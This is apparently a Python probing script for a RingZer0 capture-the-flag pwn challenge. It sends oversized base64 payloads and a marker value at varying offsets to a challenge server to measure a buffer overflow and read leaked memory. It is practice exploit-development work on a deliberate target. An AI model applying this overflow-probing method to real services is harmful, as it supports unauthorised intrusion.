#!/usr/bin/env python3
import base64
import socket
import struct
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10234


def recv_prompt(sock):
    data = b""
    sock.settimeout(8)
    while b"Please enter your base 64 string:" not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def run(payload):
    with socket.create_connection((HOST, PORT), timeout=8) as sock:
        recv_prompt(sock)
        sock.sendall(base64.b64encode(payload) + b"\n")
        sock.settimeout(0.8)
        data = b""
        while True:
            try:
                chunk = sock.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
            time.sleep(0.02)
    return data


def echo_len(reply):
    marker = b"\nYour message is: \n"
    start = reply.find(marker)
    if start < 0:
        return -1, b""
    start += len(marker)
    end = reply.find(b"\nThank you", start)
    if end < 0:
        end = len(reply)
    return end - start, reply[start:end]


def main():
    marker = struct.pack("<Q", 0xfeedfacecafebeef)
    for n in range(520, 561, 4):
        payload = bytes([ord("A") + ((n - 520) // 4) % 26]) * n
        try:
            reply = run(payload)
            elen, echo = echo_len(reply)
            leak = echo[n:n + 16] if elen > n else b""
            print(f"n={n} reply={len(reply)} echo={elen} thank={b'Thank you' in reply} leak={leak.hex()} tail={reply[-24:].hex()}")
        except Exception as exc:
            print(f"n={n} error={type(exc).__name__}: {exc}")
    for off in range(520, 553, 8):
        payload = b"A" * off + marker
        try:
            reply = run(payload)
            elen, echo = echo_len(reply)
            marker_seen = marker in echo
            print(f"marker_off={off} total={len(payload)} echo={elen} thank={b'Thank you' in reply} marker_seen={marker_seen} tail={echo[-32:].hex()}")
        except Exception as exc:
            print(f"marker_off={off} error={type(exc).__name__}: {exc}")


if __name__ == "__main__":
    main()
